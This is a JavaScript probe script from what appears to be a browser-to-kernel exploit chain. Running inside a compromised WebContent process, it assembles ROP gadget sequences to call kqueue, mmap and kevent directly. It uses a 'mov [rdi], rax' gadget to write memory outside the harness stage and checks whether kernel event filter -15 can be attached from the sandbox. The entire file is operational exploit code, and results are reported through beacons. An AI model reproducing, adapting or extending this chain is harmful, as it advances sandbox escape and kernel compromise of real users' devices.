// p907 -- filter -15 with the changelist on an mmap page, and a write outside the stage (bench hex0x42424242, 2026-12-14)
//
// WHY: every kevent naming filter -15 so far used an ARENA changelist (44 calls, EFAULT
// every time), while an all-zero kevent copies in from both the arena and an mmap page
// (p905, 8/8). Filter -15 has never been called with the changelist on the mmap page. That
// one call separates "the -15 handler faults on the arena buffer specifically" from "it
// faults on anything it is given".
//
// THE OBSTACLE, AND HOW IT IS HANDLED: the harness cannot write outside the stage from JS
// (write32/64 are stage-only), so the kevent cannot be painted on the mmap page that way.
// The chain itself can: build_call_sequence emits, for a plan item, `pop rax; <rax>; pop
// rdi; <args[0]>; <address>`, so {rax: VALUE, address: store_rax, args: [page]} becomes
// `pop rax; VALUE; pop rdi; page; mov [rdi], rax; ret`. The store_rax gadget is the one the
// harness already uses every round to record results -- but only ever INSIDE the stage.
// findings/state/STATE.md:2905 records a 14.00 chain where mov[rdi],rax did not land. So the
// write outside the stage is verified before anything is built on it:
//
//   r0  kqueue(); mmap(0, 0x4000, 3, 0x1002, 0xffffffff, 0)
//   r1  WRITE TEST: store_rax puts the 8-byte kevent header {ident 0} = 0... then the two
//       16-bit halves via a second and third store, all on the page; then getpid
//   r2  JS reads the page back with read_memory and compares byte for byte. Mismatch ->
//       the probe stops with verdict WRITE_OUTSIDE_STAGE_FAILED and never calls kevent.
//   r3  kevent(kq, page, 1, 0, 0, 0); __error()
//   r4  CONTROL: kevent(kq, arena_ev, 1, 0, 0, 0); __error()  -- the same kevent from the
//       arena, must be EFAULT as in p904/p906
//
// The kevent on the page is {ident 0, filter -15, EV_ADD|EV_ONESHOT, fflags 0, data 0,
// udata 0}, i.e. qword0 = 0, qword1 = 0x00000000_0011FFF1 (filter u16 @+8, flags u16 @+10,
// fflags u32 @+12), qword2 = 0, qword3 = 0. Only qword1 is non-zero: one store.
//
// READING:
//   page -> not EFAULT, arena control -> EFAULT   the -15 handler faults on the arena buffer
//                                                 specifically; the mmap page is the way in
//   both EFAULT                                     the -15 handler faults on anything
//   page -> 0                                      filter -15 ATTACHED from WebContent
// errno is read only after a -1 (a success does not clear the slot). Re-assignable globals.
function fm_run() {
  const T = native_context.targets;
  const r = globalThis.POC_ROUND || 0;
  if (r === 0) globalThis.POC_ROUNDS = 6;

  if (!globalThis.FM) {
    globalThis.FM = { KQUEUE: 0x16a, KEVENT: 0x16b, MMAP: 477, EV_ADD: 1, EV_ONESHOT: 0x10, kq: 0, page: 0, res: [] };
    const K = globalThis.FM;
    // qword1 of the kevent covers bytes 8..15: filter u16 @+8 (bits 0..15), flags u16 @+10
    // (bits 16..31), fflags u32 @+12 (bits 32..63, zero). So Q1 = flags<<16 | filter.
    K.Q1 = (BigInt(K.EV_ADD | K.EV_ONESHOT) << 16n) | 0xfff1n;   // 0x000000000011fff1
    K.ev = malloc(0x40);                        // the arena control kevent
    for (let i = 0; i < 0x40; i += 4) write32(K.ev + i, 0);
    write16(K.ev + 8, 0xfff1);
    write16(K.ev + 10, K.EV_ADD | K.EV_ONESHOT);
  }
  const K = globalThis.FM;
  const P = globalThis.POC_PREV || [];
  const s64 = v => (v === undefined || v === null) ? 0 : Number(BigInt.asIntN(64, typeof v === 'bigint' ? v : BigInt(v)));
  const getpid = () => [{ rax: SYSCALL.getpid, address: T.syscall_wrapper, args: [] }];
  const call = (address, args) => ({ address: address, args: args });
  const sc = (id, args) => ({ rax: id, address: T.syscall_wrapper, args: args });
  const errnoAt = (ptr) => {
    if (typeof ptr !== 'bigint' || ptr === 0n) return 'no_pointer';
    try {
      const b = read_memory(Number(ptr), 4, 'ERRNO_FM');
      return String((b[0] | (b[1] << 8) | (b[2] << 16) | (b[3] << 24)) >>> 0);
    } catch (e) { return 'read_failed'; }
  };
  // read the page back: 16 bytes at page+8 must be the painted kevent tail
  const pageCheck = () => {
    try {
      const b = read_memory(Number(K.page), 32, 'FM_PAGE');
      const q = (o) => (BigInt(b[o]) | (BigInt(b[o + 1]) << 8n) | (BigInt(b[o + 2]) << 16n) | (BigInt(b[o + 3]) << 24n) |
        (BigInt(b[o + 4]) << 32n) | (BigInt(b[o + 5]) << 40n) | (BigInt(b[o + 6]) << 48n) | (BigInt(b[o + 7]) << 56n));
      K.pageQ = [q(0), q(8), q(16), q(24)];
      return (q(0) === 0n && q(8) === K.Q1 && q(16) === 0n && q(24) === 0n) ? 'ok' : 'mismatch';
    } catch (e) { return 'read_failed:' + String((e && e.message) || e).slice(0, 30); }
  };

  let plan;
  if (r === 0) {
    plan = [sc(K.KQUEUE, []), sc(K.MMAP, [0, 0x4000, 3, 0x1002, 0xffffffff, 0])];
  } else if (r === 1) {
    K.kq = s64(P[1]);
    K.page = s64(P[2]);
    const kqOk = K.kq > 0 && K.kq < 64;
    const pageOk = Number.isSafeInteger(K.page) && K.page > 0x10000;
    beacon('FM_SETUP', 'kqfd=' + K.kq + '|mmap=0x' + (K.page >>> 0).toString(16) + '|ev=0x' + K.ev.toString(16) + '|done=1');
    flush_beacons();
    if (!kqOk || !pageOk) {
      beacon('FM_SUM', 'kqfd=' + K.kq + '|mmap=0x' + (K.page >>> 0).toString(16) + '|verdict=' + (!kqOk ? 'kqueue_refused' : 'mmap_refused') + '|done=1');
      flush_beacons();
      K.done = true;
      plan = getpid();
    } else {
      // write test: one store_rax puts qword1 of the kevent on the page; the page is zero, so
      // qword0/2/3 are already right. pop rax; Q1; pop rdi; page+8; mov [rdi],rax
      beacon('FM_CALL', 'op=store_page|addr=page+0x8|val=0x' + K.Q1.toString(16));
      flush_beacons();
      plan = [{ rax: K.Q1, address: T.store_rax, args: [K.page + 8] }, getpid()[0]];
    }
  } else if (r === 2) {
    if (K.done) { plan = getpid(); }
    else {
    const chk = pageCheck();
    beacon('FM_WRITE', 'readback=' + chk + '|q0=0x' + (K.pageQ ? K.pageQ[0].toString(16) : '?') + '|q1=0x' + (K.pageQ ? K.pageQ[1].toString(16) : '?') +
      '|q2=0x' + (K.pageQ ? K.pageQ[2].toString(16) : '?') + '|q3=0x' + (K.pageQ ? K.pageQ[3].toString(16) : '?') + '|done=1');
    flush_beacons();
    if (chk !== 'ok') {
      beacon('FM_SUM', 'verdict=WRITE_OUTSIDE_STAGE_FAILED|readback=' + chk + '|done=1');
      flush_beacons();
      K.done = true;
      plan = getpid();
    } else {
      beacon('FM_CALL', 'op=kevent_page|kq=' + K.kq + '|ptr=page|n=1');
      flush_beacons();
      plan = [sc(K.KEVENT, [K.kq, K.page, 1, 0, 0, 0]), call(T.errno_fn, [])];
    }
    }
  } else if (r === 3) {
    if (K.done) { plan = getpid(); }
    else {
    K.r_page = s64(P[1]);
    K.e_page = errnoAt(P[2]);
    beacon('FM_R1', 'kevent_page=' + K.r_page + '|errno=' + K.e_page + '|done=1');
    flush_beacons();
    beacon('FM_CALL', 'op=kevent_arena_ctl|kq=' + K.kq + '|ptr=arena|n=1');
    flush_beacons();
    plan = [sc(K.KEVENT, [K.kq, K.ev, 1, 0, 0, 0]), call(T.errno_fn, [])];
    }
  } else if (r === 4) {
    // the summary round: POC_PREV here is the arena control round's [pid, kevent_arena, errno_ptr]
    if (K.done) { plan = getpid(); }
    else {
    K.r_arena = s64(P[1]);
    K.e_arena = errnoAt(P[2]);
    const code = (ret, e) => (ret === -1) ? e : '0';
    const ep = code(K.r_page, K.e_page), ea = code(K.r_arena, K.e_arena);
    const ctlOk = (ea === '14');
    let verdict;
    if (!ctlOk) verdict = 'VOID_arena_control_not_EFAULT';
    else if (ep === '14') verdict = 'FAULT_ON_ANY_BUFFER';
    else if (ep === '0') verdict = 'FILTER15_ATTACHED';
    else verdict = 'PAGE_' + ep;
    beacon('FM_SUM', 'kqfd=' + K.kq + '|mmap=0x' + (K.page >>> 0).toString(16) +
      '|kevent_page=' + K.r_page + '|errno_page=' + ep + '|kevent_arena=' + K.r_arena + '|errno_arena=' + ea +
      '|ctl_ok=' + (ctlOk ? 1 : 0) + '|verdict=' + verdict + '|alive=1|done=1');
    flush_beacons();
    plan = getpid();
    }
  } else {
    plan = getpid();                         // r >= 5: nothing left (the loop ends at fm_done)
  }

  globalThis.POC_TAGS = ['call0', 'call1'];
  return plan;
}

function fm_done() {
  return (globalThis.POC_ROUND || 0) >= 4;   // the summary round
}

var poc_run = fm_run;
var poc_done = fm_done;
